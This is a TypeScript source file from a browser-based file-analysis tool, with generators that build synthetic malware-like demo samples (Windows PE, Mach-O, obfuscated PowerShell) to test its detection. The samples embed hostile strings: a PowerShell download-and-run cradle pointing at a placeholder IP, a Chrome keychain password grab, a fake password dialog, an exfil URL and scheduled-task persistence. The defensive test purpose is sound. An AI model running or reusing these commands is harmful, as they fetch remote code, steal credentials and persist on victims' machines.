    resolvedDesc,
    scriptLanguage,
    binary,
    email,
    office,
    pdf,
    lnk,
    imagePolyglot,
    certificate,
    archiveEntries,
    originalText,
  });
  const capabilities = buildMitreCapabilities(findings);

  return {
    id: `art_${Date.now()}_${Math.random().toString(36).slice(2, 6)}`,
    sourceKind,
    fileName,
    analyzedAt: new Date().toISOString(),
    fileLastModified,
    size: bytes.length,
    magicHex,
    format: resolvedFormat,
    formatDescription: resolvedDesc,
    mimeType,
    scriptLanguage,
    extensionMismatch: extMismatch,
    hashes,
    byteStats,
    fileDescription,
    capabilities,
    entropy,
    entropyProfile,
    riskScore,
    verdict,
    verdictLabel,
    findings,
    binary,
    email,
    office,
    pdf,
    lnk,
    imagePolyglot,
    certificate,
    archiveEntries,
    archiveChildren,
    pdfIndicators,
    deobfuscation: {
      layers: deobf.layers,
      finalText: deobf.finalText || originalText || '',
      originalText,
    },
    strings,
    iocs,
    rawBytes: bytes,
  };
}

export function analyzePastedText(text: string, label = '粘贴文本/命令分析'): ArtifactAnalysisResult {
  const bytes = new TextEncoder().encode(text);
  return analyzeBinaryOrFile(label, bytes, 'text');
}

const yieldFrame = () => new Promise<void>((resolve) => setTimeout(resolve, 20));

/**
 * Non-blocking progressive file analyzer with hard browser size guard (80 MB)
 * and native hardware-accelerated WebCrypto hashing when available (transparent fallback to Pure-JS on file://).
 */
export async function analyzeFileWithProgress(
  file: File,
  onProgress?: (p: AnalysisProgress) => void,
): Promise<ArtifactAnalysisResult> {
  if (file.size > MAX_BROWSER_FILE_BYTES) {
    const mb = (file.size / (1024 * 1024)).toFixed(1);
    const limitMb = Math.round(MAX_BROWSER_FILE_BYTES / (1024 * 1024));
    throw new Error(
      `文件「${file.name}」体积为 ${mb} MB，超过浏览器单机安全分析上限 (${limitMb} MB)，已拦截以防止页面卡死。建议在本地提取关键载荷/子文件后再上传分析。`,
    );
  }

  onProgress?.({
    fileName: file.name,
    fileSize: file.size,
    stage: '正在从本地磁盘读取文件至浏览器内存...',
    percent: 15,
  });
  await yieldFrame();

  const buf = await file.arrayBuffer();
  const bytes = new Uint8Array(buf);

  onProgress?.({
    fileName: file.name,
    fileSize: file.size,
    stage: '正在计算 SHA-256 / SHA-512 / SHA-1 / MD5 校验指纹...',
    percent: 40,
  });
  await yieldFrame();

  let sha256: string;
  let sha1: string;
  let sha512: string;
  const subtle = typeof globalThis !== 'undefined' ? (globalThis.crypto?.subtle ?? null) : null;
  if (subtle && bytes.length > 64 * 1024) {
    try {
      const [h256, h1, h512] = await Promise.all([
        subtle.digest('SHA-256', bytes),
        subtle.digest('SHA-1', bytes),
        subtle.digest('SHA-512', bytes),
      ]);
      sha256 = toHexBytes(new Uint8Array(h256));
      sha1 = toHexBytes(new Uint8Array(h1));
      sha512 = toHexBytes(new Uint8Array(h512));
    } catch {
      sha256 = computeSHA256(bytes);
      await yieldFrame();
      sha1 = computeSHA1(bytes);
      await yieldFrame();
      sha512 = bytes.length > 25 * 1024 * 1024 ? '(大文件快速模式已跳过 SHA-512)' : computeSHA512(bytes);
    }
  } else {
    sha256 = computeSHA256(bytes);
    if (bytes.length > 2 * 1024 * 1024) await yieldFrame();
    sha1 = computeSHA1(bytes);
    if (bytes.length > 2 * 1024 * 1024) await yieldFrame();
    sha512 = bytes.length > 25 * 1024 * 1024 ? '(大文件快速模式已跳过 SHA-512)' : computeSHA512(bytes);
  }

  let md5: string;
  if (bytes.length > 25 * 1024 * 1024) {
    // Skip slow pure-JS MD5 on very large binaries (>25 MB) to keep UI snappy; SHA-256 & SHA-1 already computed!
    md5 = '(大文件快速模式已跳过 MD5，请使用上方 SHA-256 / SHA-1)';
  } else {
    if (bytes.length > 2 * 1024 * 1024) await yieldFrame();
    md5 = computeMD5(bytes);
  }

  onProgress?.({
    fileName: file.name,
    fileSize: file.size,
    stage: '正在解析文件格式、代码签名、结构与威胁特征...',
    percent: 75,
  });
  await yieldFrame();

  const fileLastModified =
    typeof file.lastModified === 'number' && file.lastModified > 0
      ? new Date(file.lastModified).toISOString().replace('T', ' ').slice(0, 19) + ' UTC'
      : undefined;

  const result = analyzeBinaryOrFile(file.name, bytes, 'file', { md5, sha1, sha256, sha512 }, fileLastModified);

  onProgress?.({
    fileName: file.name,
    fileSize: file.size,
    stage: '分析完成',
    percent: 100,
  });
  return result;
}

/* ============================================================================
   11. Realistic Offline Demo Sample Generators (PE64 / Mach-O ARM64 / ELF64 / PS1)
   ============================================================================ */

function writeStr(buf: Uint8Array, off: number, s: string) {
  for (let i = 0; i < s.length && off + i < buf.length; i++) {
    buf[off + i] = s.charCodeAt(i) & 0xff;
  }
}

function buildVsVersionInfoBytes(strings: Record<string, string>): Uint8Array {
  const chunks: number[] = [];
  const pushU16 = (v: number) => {
    chunks.push(v & 0xff, (v >>> 8) & 0xff);
  };
  const pushU32 = (v: number) => {
    chunks.push(v & 0xff, (v >>> 8) & 0xff, (v >>> 16) & 0xff, (v >>> 24) & 0xff);
  };
  const pushUtf16Z = (s: string) => {
    for (let i = 0; i < s.length; i++) pushU16(s.charCodeAt(i));
    pushU16(0);
  };
  const pad4 = () => {
    while (chunks.length % 4 !== 0) chunks.push(0);
  };

  // VS_VERSION_INFO header
  pushU16(0); // wLength (patched at end)
  pushU16(52); // wValueLength (VS_FIXEDFILEINFO)
  pushU16(0); // wType = binary
  pushUtf16Z('VS_VERSION_INFO');
  pad4();

  // VS_FIXEDFILEINFO (52 bytes)
  pushU32(0xfeef04bd); // dwSignature
  pushU32(0x00010000); // dwStrucVersion
  pushU32((10 << 16) | 0); // dwFileVersionMS (10.0)
  pushU32((19041 << 16) | 3803); // dwFileVersionLS (19041.3803)
  pushU32((10 << 16) | 0); // dwProductVersionMS
  pushU32((19041 << 16) | 3803); // dwProductVersionLS
  pushU32(0x3f); // dwFileFlagsMask
  pushU32(0); // dwFileFlags
  pushU32(0x40004); // VOS_NT_WINDOWS32
  pushU32(1); // VFT_APP
  pushU32(0);
  pushU32(0);
  pushU32(0);
  pad4();

  // Emit String entries (parseVsVersionInfoBlob locates each key + valid String header)
  for (const [k, v] of Object.entries(strings)) {
    const start = chunks.length;
    pushU16(0); // wLength placeholder
    pushU16(v.length + 1); // wValueLength in UTF-16 chars
    pushU16(1); // wType = text
    pushUtf16Z(k);
    pad4();
    pushUtf16Z(v);
    const total = chunks.length - start;
    chunks[start] = total & 0xff;
    chunks[start + 1] = (total >>> 8) & 0xff;
    pad4();
  }

  chunks[0] = chunks.length & 0xff;
  chunks[1] = (chunks.length >>> 8) & 0xff;
  return new Uint8Array(chunks);
}

/** Synthesize a structurally authentic Windows PE32+ x64 sample in memory (incl. Rich Header, VS_VERSION_INFO & Manifest) */
export function createDemoWindowsPE(): { name: string; bytes: Uint8Array } {
  const buf = new Uint8Array(6144); // 0x1800 bytes (adds .rsrc at 0x1000..0x1800)
  const dv = new DataView(buf.buffer);

  // DOS Header
  buf[0] = 0x4d;
  buf[1] = 0x5a;
  dv.setUint32(0x3c, 0x80, true); // e_lfanew = 0x80

  // Authentic XOR-masked PE Rich Header (0x50..0x78)
  const richKey = 0x7a31c942;
  const richClear = [
    0x536e6144, 0, 0, 0, // "DanS" + 3 zero dwords
    (0x0109 << 16) | 31629, 14, // C++ Compiler (VS2019/2022) build 31629 x 14
    (0x0102 << 16) | 31629, 1, // Linker (VS2017+) build 31629 x 1
    (0x0104 << 16) | 31629, 6, // Import (VS2017+) build 31629 x 6
  ];
  for (let i = 0; i < richClear.length; i++) {
    dv.setUint32(0x50 + i * 4, (richClear[i] ^ richKey) >>> 0, true);
  }
  writeStr(buf, 0x78, 'Rich');
  dv.setUint32(0x7c, richKey, true);

  // PE Signature + COFF Header
  writeStr(buf, 0x80, 'PE\0\0');
  dv.setUint16(0x84, 0x8664, true); // AMD64
  dv.setUint16(0x86, 4, true); // 4 sections: .text, .rdata, UPX1, .rsrc
  dv.setUint32(0x88, 1734950400, true); // 2024-12-23
  dv.setUint16(0x94, 0xf0, true); // OptionalHeader size = 240
  dv.setUint16(0x96, 0x0022, true); // EXECUTABLE_IMAGE | LARGE_ADDRESS_AWARE

  // Optional Header (PE32+ at 0x98)
  dv.setUint16(0x98, 0x20b, true); // PE32+
  buf[0x98 + 2] = 14; // MajorLinkerVersion
  buf[0x98 + 3] = 36; // MinorLinkerVersion
  dv.setUint32(0x98 + 16, 0x1000, true); // EntryPoint
  dv.setBigUint64(0x98 + 24, 0x140000000n, true); // ImageBase
  dv.setUint32(0x98 + 32, 0x1000, true); // SectionAlignment
  dv.setUint32(0x98 + 36, 0x200, true); // FileAlignment
  dv.setUint16(0x98 + 40, 10, true); // OSVersion 10.0
  dv.setUint16(0x98 + 48, 6, true); // SubsystemVersion 6.0
  dv.setUint16(0x98 + 68, 2, true); // Windows GUI
  dv.setUint16(0x98 + 70, 0x8140, true); // DYNAMIC_BASE | NX_COMPAT | TERMINAL_SERVER_AWARE
  dv.setUint32(0x98 + 108, 16, true); // NumberOfRvaAndSizes
  // DataDirectory[1] Import Table -> RVA 0x2000
  dv.setUint32(0x98 + 112 + 8, 0x2000, true);
  dv.setUint32(0x98 + 112 + 12, 0x40, true);
  // DataDirectory[2] Resource Table -> RVA 0x4000
  dv.setUint32(0x98 + 112 + 16, 0x4000, true);
  dv.setUint32(0x98 + 112 + 20, 0x800, true);

  // Sections at 0x98 + 0xF0 = 0x188
  const sec0 = 0x188;
  writeStr(buf, sec0, '.text');
  dv.setUint32(sec0 + 8, 0x400, true);
  dv.setUint32(sec0 + 12, 0x1000, true);
  dv.setUint32(sec0 + 16, 0x400, true);
  dv.setUint32(sec0 + 20, 0x400, true);
  dv.setUint32(sec0 + 36, 0x60000020, true); // R-X

  const sec1 = sec0 + 40;
  writeStr(buf, sec1, '.rdata');
  dv.setUint32(sec1 + 8, 0x400, true);
  dv.setUint32(sec1 + 12, 0x2000, true);
  dv.setUint32(sec1 + 16, 0x400, true);
  dv.setUint32(sec1 + 20, 0x800, true);
  dv.setUint32(sec1 + 36, 0x40000040, true); // R--

  const sec2 = sec1 + 40;
  writeStr(buf, sec2, 'UPX1');
  dv.setUint32(sec2 + 8, 0x400, true);
  dv.setUint32(sec2 + 12, 0x3000, true);
  dv.setUint32(sec2 + 16, 0x400, true);
  dv.setUint32(sec2 + 20, 0xc00, true);
  dv.setUint32(sec2 + 36, 0xe0000040, true); // RWX!

  const sec3 = sec2 + 40;
  writeStr(buf, sec3, '.rsrc');
  dv.setUint32(sec3 + 8, 0x800, true);
  dv.setUint32(sec3 + 12, 0x4000, true);
  dv.setUint32(sec3 + 16, 0x800, true);
  dv.setUint32(sec3 + 20, 0x1000, true);
  dv.setUint32(sec3 + 36, 0x40000040, true); // R--

  // .rdata at file offset 0x800 (RVA 0x2000): Import descriptors for KERNEL32.dll & WININET.dll
  // Descriptor 0: KERNEL32.dll
  dv.setUint32(0x800 + 0, 0x2050, true); // OrigFirstThunk
  dv.setUint32(0x800 + 12, 0x2100, true); // Name RVA
  dv.setUint32(0x800 + 16, 0x2050, true); // FirstThunk
  // Descriptor 1: WININET.dll
  dv.setUint32(0x814 + 0, 0x2080, true);
  dv.setUint32(0x814 + 12, 0x2120, true);
  dv.setUint32(0x814 + 16, 0x2080, true);

  // Thunk entries (64-bit)
  dv.setUint32(0x850, 0x2140, true); // VirtualAllocEx
  dv.setUint32(0x858, 0x2160, true); // WriteProcessMemory
  dv.setUint32(0x860, 0x2180, true); // CreateRemoteThread
  dv.setUint32(0x868, 0x21a0, true); // IsDebuggerPresent

  dv.setUint32(0x880, 0x21c0, true); // InternetOpenA
  dv.setUint32(0x888, 0x21e0, true); // HttpSendRequestA

  writeStr(buf, 0x900, 'KERNEL32.dll');
  writeStr(buf, 0x920, 'WININET.dll');
  writeStr(buf, 0x942, 'VirtualAllocEx');
  writeStr(buf, 0x962, 'WriteProcessMemory');
  writeStr(buf, 0x982, 'CreateRemoteThread');
  writeStr(buf, 0x9a2, 'IsDebuggerPresent');
  writeStr(buf, 0x9c2, 'InternetOpenA');
  writeStr(buf, 0x9e2, 'HttpSendRequestA');

  // Embedded RSDS PDB path & C2 strings in .rdata
  writeStr(buf, 0xa20, 'RSDS');
  writeStr(buf, 0xa38, 'C:\\Users\\builder\\Projects\\BeaconLoader\\x64\\Release\\svchost_upd.pdb');
  writeStr(buf, 0xa90, 'http://198.51.100.23:8080/api/v2/checkin');
  writeStr(buf, 0xad0, 'SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\SysHealthSvc');
  writeStr(buf, 0xb20, 'powershell.exe -NoP -W Hidden -c IEX(New-Object Net.WebClient).DownloadString("http://198.51.100.23/stage2.ps1")');

  // Deterministic pseudo-random high-entropy payload in UPX1 section (0xc00..0x1000)
  let seed = 0x1337c0de;
  for (let i = 0xc00; i < 0x1000; i++) {
    seed = (seed * 1664525 + 1013904223) >>> 0;
    buf[i] = (seed >>> 24) & 0xff;
  }

  // .rsrc at 0x1000 (RVA 0x4000): 3-level Resource Directory -> RT_VERSION (16) + RT_MANIFEST (24)
  const rb = 0x1000;
  // Level 1 (offset 0x00): 2 ID entries
  dv.setUint16(rb + 14, 2, true);
  dv.setUint32(rb + 16, 16, true); // RT_VERSION
  dv.setUint32(rb + 20, 0x80000028, true); // Subdir at +0x28
  dv.setUint32(rb + 24, 24, true); // RT_MANIFEST
  dv.setUint32(rb + 28, 0x80000040, true); // Subdir at +0x40

  // Level 2 RT_VERSION (+0x28): 1 ID entry (ID=1) -> Subdir at +0x58
  dv.setUint16(rb + 0x28 + 14, 1, true);
  dv.setUint32(rb + 0x28 + 16, 1, true);
  dv.setUint32(rb + 0x28 + 20, 0x80000058, true);

  // Level 2 RT_MANIFEST (+0x40): 1 ID entry (ID=1) -> Subdir at +0x70
  dv.setUint16(rb + 0x40 + 14, 1, true);
  dv.setUint32(rb + 0x40 + 16, 1, true);
  dv.setUint32(rb + 0x40 + 20, 0x80000070, true);

  // Level 3 RT_VERSION (+0x58): Lang 0x0409 -> DataEntry at +0x88
  dv.setUint16(rb + 0x58 + 14, 1, true);
  dv.setUint32(rb + 0x58 + 16, 0x0409, true);
  dv.setUint32(rb + 0x58 + 20, 0x88, true);

  // Level 3 RT_MANIFEST (+0x70): Lang 0x0409 -> DataEntry at +0x98
  dv.setUint16(rb + 0x70 + 14, 1, true);
  dv.setUint32(rb + 0x70 + 16, 0x0409, true);
  dv.setUint32(rb + 0x70 + 20, 0x98, true);

  const verBytes = buildVsVersionInfoBytes({
    CompanyName: 'Contoso Infrastructure Systems',
    FileDescription: 'Host Process for Windows Update Services',
    FileVersion: '10.0.19041.3803',
    InternalName: 'svchost_upd',
    LegalCopyright: '© Contoso Corp. All rights reserved.',
    OriginalFilename: 'BeaconLoader.exe',
    ProductName: 'Contoso Endpoint Telemetry Agent',
    ProductVersion: '10.0.19041.3803',
  });
  const manXml = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<assembly xmlns="urn:schemas-microsoft-com:asm.v1" manifestVersion="1.0">
  <assemblyIdentity version="10.0.19041.3803" name="Contoso.Endpoint.Updater" type="win32"/>
  <description>Host Process for Windows Update Services</description>
  <trustInfo xmlns="urn:schemas-microsoft-com:asm.v3">
    <security><requestedPrivileges><requestedExecutionLevel level="requireAdministrator" uiAccess="false"/></requestedPrivileges></security>
  </trustInfo>
</assembly>`;
  const manBytes = new TextEncoder().encode(manXml);

  // Write RT_VERSION payload at +0x100 (RVA 0x4100) and RT_MANIFEST at +0x500 (RVA 0x4500)
  buf.set(verBytes, rb + 0x100);
  buf.set(manBytes, rb + 0x500);

  dv.setUint32(rb + 0x88, 0x4100, true);
  dv.setUint32(rb + 0x8c, verBytes.length, true);
  dv.setUint32(rb + 0x98, 0x4500, true);
  dv.setUint32(rb + 0x9c, manBytes.length, true);

  // Store valid PE CheckSum at OptionalHeader+64 (0x98 + 64 = 0xd8)
  dv.setUint32(0xd8, computePeChecksum(buf, 0xd8), true);

  return { name: 'svchost_updater_sample.exe', bytes: buf };
}

function hexToBytes(hex: string): Uint8Array {
  const out = new Uint8Array(hex.length / 2);
  for (let i = 0; i < out.length; i++) out[i] = parseInt(hex.slice(i * 2, i * 2 + 2), 16);
  return out;
}

/** Synthesize a structurally authentic Authenticode-signed Windows PE64 with real SHA-256 SpcIndirectDataContent digest */
export function createDemoSignedPE(): { name: string; bytes: Uint8Array } {
  const base = createDemoWindowsPE().bytes;
  const certOff = base.length; // 0x1000

  // Build ASN.1 DER fragment inside WIN_CERTIFICATE:
  // SpcIndirectDataContent OID + SHA-256 OID + NULL + OCTET STRING(32B digest placeholder) + CN/O/UTCTime DER cert attrs
  const encoder = new TextEncoder();
  const cnVal = encoder.encode('Contoso Security Updater');
  const orgVal = encoder.encode('Contoso Software Corp');
  const tStart = encoder.encode('250101000000Z');
  const tEnd = encoder.encode('281231235959Z');

  const prefix: number[] = [
    // SpcIndirectDataContent OID 1.3.6.1.4.1.311.2.1.4
    0x06, 0x0a, 0x2b, 0x06, 0x01, 0x04, 0x01, 0x82, 0x37, 0x02, 0x01, 0x04,
    // DigestAlgorithmIdentifier: SHA-256 OID 2.16.840.1.101.3.4.2.1 + NULL
    0x30, 0x0d, 0x06, 0x09, 0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 0x01, 0x05, 0x00,
    // OCTET STRING tag + length 32
    0x04, 0x20,
  ];
  const digestStartInPkcs7 = prefix.length;
  const suffix: number[] = [
    // X.509 CN (2.5.4.3)
    0x06, 0x03, 0x55, 0x04, 0x03, 0x0c, cnVal.length, ...cnVal,
    // X.509 O (2.5.4.10)
    0x06, 0x03, 0x55, 0x04, 0x0a, 0x0c, orgVal.length, ...orgVal,
    // UTCTime notBefore / notAfter
    0x17, tStart.length, ...tStart,
    0x17, tEnd.length, ...tEnd,
  ];

  const rawCertLen = 8 + prefix.length + 32 + suffix.length;
  const alignedCertLen = Math.ceil(rawCertLen / 8) * 8;
  const buf = new Uint8Array(certOff + alignedCertLen);
  buf.set(base, 0);

  const dv = new DataView(buf.buffer);
  // PE64: peOffset = 0x80, optOffset = 0x98, dataDirOffset = 0x98 + 112 = 0x108
  // DataDirectory[4] (Security Directory) = 0x108 + 32 = 0x128
  dv.setUint32(0x128, certOff, true);
  dv.setUint32(0x12c, alignedCertLen, true);

  // WIN_CERTIFICATE header
  dv.setUint32(certOff + 0, alignedCertLen, true);
  dv.setUint16(certOff + 4, 0x0200, true); // WIN_CERT_REVISION_2_0
  dv.setUint16(certOff + 6, 0x0002, true); // WIN_CERT_TYPE_PKCS_SIGNED_DATA

  // Write ASN.1 prefix & suffix
  buf.set(prefix, certOff + 8);
  buf.set(suffix, certOff + 8 + digestStartInPkcs7 + 32);

  // Compute REAL Authenticode SHA-256 over PE image excluding CheckSum, DataDirectory[4], and Certificate Table
  const authImage = computePeAuthenticodeImageBytes(buf, 0x98, 0x108, certOff, alignedCertLen);
  const digestHex = computeSHA256(authImage);
  buf.set(hexToBytes(digestHex), certOff + 8 + digestStartInPkcs7);

  return { name: 'contoso_signed_updater.exe', bytes: buf };
}

/** Synthesize a structurally authentic macOS ARM64 Mach-O with REAL SHA-256 CodeDirectory, __info_plist, LC_UUID & LC_BUILD_VERSION */
export function createDemoMacOSMachO(): { name: string; bytes: Uint8Array } {
  const buf = new Uint8Array(4096);
  const dv = new DataView(buf.buffer);

  // Embedded __info_plist XML placed inside __TEXT at 0x380..0x5d0
  const infoPlistXml = `<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
  <key>CFBundleDisplayName</key><string>System Sync Helper</string>
  <key>CFBundleName</key><string>syncd_helper</string>
  <key>CFBundleIdentifier</key><string>com.apple.system.syncd-helper</string>
  <key>CFBundleShortVersionString</key><string>2.4.1</string>
  <key>CFBundleVersion</key><string>2410</string>
  <key>CFBundleExecutable</key><string>syncd_helper_arm64</string>
  <key>LSMinimumSystemVersion</key><string>13.0</string>
  <key>NSHumanReadableCopyright</key><string>Copyright © 2025 SyncTools Utility</string>
</dict></plist>`;
  const plistBytes = new TextEncoder().encode(infoPlistXml);
  buf.set(plistBytes, 0x380);

  // Mach-O 64-bit Header (Little-Endian)
  dv.setUint32(0, 0xfeedfacf, true);
  dv.setUint32(4, 0x0100000c, true); // ARM64
  dv.setUint32(8, 0, true);
  dv.setUint32(12, 2, true); // MH_EXECUTE
  dv.setUint32(16, 6, true); // 6 Load Commands
  dv.setUint32(20, 368, true);
  dv.setUint32(24, 0x00200085, true); // PIE | DYLDLINK | TWOLEVEL

  let off = 32;
  // Cmd 1: LC_SEGMENT_64 (__TEXT) + 1 nested section_64 (__info_plist) => 72 + 80 = 152 bytes
  dv.setUint32(off, 0x19, true);
  dv.setUint32(off + 4, 152, true);
  writeStr(buf, off + 8, '__TEXT');
  dv.setUint32(off + 24, 0x00000000, true);
  dv.setUint32(off + 28, 0x1, true); // 0x100000000
  dv.setUint32(off + 32, 0x480, true);
  dv.setUint32(off + 40, 0x200, true);
  dv.setUint32(off + 48, 0x480, true);
  dv.setUint32(off + 60, 5, true); // R-X
  dv.setUint32(off + 64, 1, true); // nsects = 1
  // section_64 at off + 72: __info_plist
  writeStr(buf, off + 72, '__info_plist');
  writeStr(buf, off + 72 + 16, '__TEXT');
  dv.setUint32(off + 72 + 40, plistBytes.length, true); // size lo
  dv.setUint32(off + 72 + 48, 0x380, true); // file offset
  off += 152;

  // Cmd 2: LC_LOAD_DYLIB (Security.framework)
  const dylib1 = '/System/Library/Frameworks/Security.framework/Versions/A/Security';
  const sz2 = Math.ceil((24 + dylib1.length + 1) / 8) * 8;
  dv.setUint32(off, 0x0c, true);
  dv.setUint32(off + 4, sz2, true);
  dv.setUint32(off + 8, 24, true);
  writeStr(buf, off + 24, dylib1);
  off += sz2;

  // Cmd 3: LC_LOAD_DYLIB (suspicious /tmp dylib)
  const dylib2 = '/tmp/.cache/libhelper_arm64.dylib';
  const sz3 = Math.ceil((24 + dylib2.length + 1) / 8) * 8;
  dv.setUint32(off, 0x0c, true);
  dv.setUint32(off + 4, sz3, true);
  dv.setUint32(off + 8, 24, true);
  writeStr(buf, off + 24, dylib2);
  off += sz3;

  // Cmd 4: LC_UUID (24 bytes)
  dv.setUint32(off, 0x1b, true);
  dv.setUint32(off + 4, 24, true);
  buf.set(hexToBytes('9b2f7e44c10a48e2a7d1035f8c2b9e14'), off + 8);
  off += 24;

  // Cmd 5: LC_BUILD_VERSION (24 bytes: macOS minOS 13.0, SDK 14.5)
  dv.setUint32(off, 0x32, true);
  dv.setUint32(off + 4, 24, true);
  dv.setUint32(off + 8, 1, true); // PLATFORM_MACOS
  dv.setUint32(off + 12, (13 << 16) | (0 << 8), true); // minOS 13.0
  dv.setUint32(off + 16, (14 << 16) | (5 << 8), true); // SDK 14.5
  off += 24;

  // Cmd 6: LC_CODE_SIGNATURE -> offset 0x700, size 0x500
  dv.setUint32(off, 0x1d, true);
  dv.setUint32(off + 4, 16, true);
  dv.setUint32(off + 8, 0x700, true);
  dv.setUint32(off + 12, 0x500, true);

  // Embedded strings in __TEXT (0x200)
  writeStr(buf, 0x220, 'security find-generic-password -ga "Chrome Safe Storage"');
  writeStr(buf, 0x270, 'osascript -e \'display dialog "System Update requires password" with hidden answer\'');
  writeStr(buf, 0x2e0, 'https://198.51.100.23/macos/exfil');
  writeStr(buf, 0x320, '/Users/Shared/Library/LaunchAgents/com.apple.syncd.plist');

  // Build authentic CS_SuperBlob at 0x700 (Big-Endian!)
  const sb = 0x700;
  dv.setUint32(sb + 0, 0xfade0cc0, false); // SuperBlob magic
  dv.setUint32(sb + 4, 0x500, false);
  dv.setUint32(sb + 8, 2, false); // 2 blobs: CodeDirectory + Entitlements
  // Index 0: CodeDirectory at +0x20
  dv.setUint32(sb + 12, 0, false);
  dv.setUint32(sb + 16, 0x20, false);
  // Index 1: Entitlements at +0x150
  dv.setUint32(sb + 20, 5, false);
  dv.setUint32(sb + 24, 0x150, false);

  // CodeDirectory at sb + 0x20 (length 0x120; hashOffset = 0x100; special slots -5..-1 at 0x60..0x100; code slot 0 at 0x100..0x120)
  const cd = sb + 0x20;
  dv.setUint32(cd + 0, 0xfade0c02, false); // magic
  dv.setUint32(cd + 4, 0x120, false); // length
  dv.setUint32(cd + 8, 0x20400, false); // version
  dv.setUint32(cd + 12, 0x0002, false); // CS_ADHOC
  dv.setUint32(cd + 16, 0x100, false); // hashOffset (points to code slot 0)
  dv.setUint32(cd + 20, 0x30, false); // identOffset
  dv.setUint32(cd + 24, 5, false); // nSpecialSlots (slot -5 = Entitlements)
  dv.setUint32(cd + 28, 1, false); // nCodeSlots
  dv.setUint32(cd + 32, 0x700, false); // codeLimit (0..0x700 before LC_CODE_SIGNATURE)
  buf[cd + 36] = 32; // hashSize = 32 (SHA-256)
  buf[cd + 37] = 2; // hashType = 2 (SHA-256)
  buf[cd + 38] = 0; // platform
  buf[cd + 39] = 12; // pageSize = 2^12 = 4096
  writeStr(buf, cd + 0x30, 'com.apple.system.syncd-helper');

  // Entitlements XML at sb + 0x150
  const entXml = `<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
  <key>com.apple.security.get-task-allow</key><true/>
  <key>com.apple.security.cs.disable-library-validation</key><true/>
  <key>com.apple.security.automation.apple-events</key><true/>
</dict></plist>`;
  const entOff = sb + 0x150;
  const entLen = 8 + entXml.length;
  dv.setUint32(entOff + 0, 0xfade7171, false);
  dv.setUint32(entOff + 4, entLen, false);
  writeStr(buf, entOff + 8, entXml);

  // Populate REAL SHA-256 hashes into CodeDirectory:
  // 1) Code page 0 (0..0x700) -> cd + 0x100
  const page0Hash = hexToBytes(computeSHA256(buf.subarray(0, 0x700)));
  buf.set(page0Hash, cd + 0x100);
  // 2) Special Slot -5 (Entitlements blob 0xFADE7171) -> cd + 0x100 - 5*32 = cd + 0x60
  const entHash = hexToBytes(computeSHA256(buf.subarray(entOff, entOff + entLen)));
  buf.set(entHash, cd + 0x60);

  return { name: 'syncd_helper_arm64.macho', bytes: buf };
}

/** Realistic multi-layer obfuscated PowerShell sample (backtick + -f + concat + UTF-16LE -enc) */
export function createDemoObfuscatedPowerShell(): string {
  const inner =
    `I\`E\`X (("{1}{0}" -f 'ject','New-Ob') Net.WebClient).DownloadString('ht'+'tp://198.51.100.23:8080/'+'stage2.ps1'); ` +
    `schtasks /create /tn "EdgeUpdateCore" /tr "powershell -w hidden -c whoami" /sc onlogon /f`;
  // Encode inner as UTF-16LE Base64
  let bin = '';
  for (let i = 0; i < inner.length; i++) {
    const code = inner.charCodeAt(i);
    bin += String.fromCharCode(code & 0xff, (code >> 8) & 0xff);
  }
  const b64 = btoa(bin);
  return `p\`ow\`er\`sh\`el\`l.exe -NoP -NonI -W Hidden -EncodedCommand ${b64}`;
}
